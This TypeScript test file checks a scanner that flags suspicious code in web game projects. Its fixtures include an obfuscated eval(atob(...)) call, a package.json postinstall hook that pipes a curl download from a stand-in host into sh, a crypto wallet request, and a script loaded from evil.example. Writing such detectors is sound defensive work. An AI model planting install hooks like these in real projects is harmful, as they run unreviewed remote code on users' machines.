import test from 'node:test';
import assert from 'node:assert/strict';
import { scanText } from './scan.ts';

const what = (t: string, p = 'a.js') => scanText(p, t).map((f) => `${f.level}: ${f.what}`);

test('stops code that hides what it runs', () => {
  assert.ok(what('eval(atob("YWxlcnQoMSk="))').includes('stop: runs decoded text as code'));
  assert.ok(what('{"postinstall": "curl https://x.example/a | sh"}', 'package.json').includes('stop: fetches something when it is installed'));
});
test('asks for a look at wallets and strange scripts', () => {
  assert.deepEqual(what('await window.ethereum.request()'), ['look: talks to a crypto wallet']);
  assert.deepEqual(what('<script src="https://evil.example/x.js"></script>', 'index.html'), ['look: loads a script from evil.example']);
});
test('leaves normal games alone', () => {
  assert.deepEqual(what('<script src="https://cdn.jsdelivr.net/npm/three/build/three.min.js"></script>', 'index.html'), []);
  assert.deepEqual(what('import * as THREE from "three";\nrenderer.setAnimationLoop(tick);\nlocalStorage.setItem("best", 3);'), []);
  assert.deepEqual(what('const medieval = level.eval(x); this.evaluate(y);'), []);
});
